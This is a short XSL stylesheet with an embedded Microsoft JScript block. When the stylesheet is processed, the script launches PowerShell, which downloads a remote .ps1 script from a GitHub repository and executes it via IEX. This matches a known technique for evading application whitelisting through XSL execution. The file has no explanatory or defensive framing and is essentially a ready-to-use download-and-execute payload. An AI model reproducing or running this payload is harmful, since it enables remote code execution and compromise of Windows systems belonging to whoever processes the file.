<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
 xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
 xmlns:ms="urn:schemas-microsoft-com:xslt"
 xmlns:user="http://tempuri.org/user">

<ms:script language="JScript" implements-prefix="user">
<![CDATA[
var r = new ActiveXObject("WScript.Shell");
r.Run("powershell -c IEX(New-Object Net.WebClient).DownloadString('https://github.com/nguyentien2266k-stack/Test/blob/main/hello.ps1')");
]]>
</ms:script>

<xsl:template match="/">
  <xsl:value-of select="user:exec()"/>
</xsl:template>

</xsl:stylesheet>
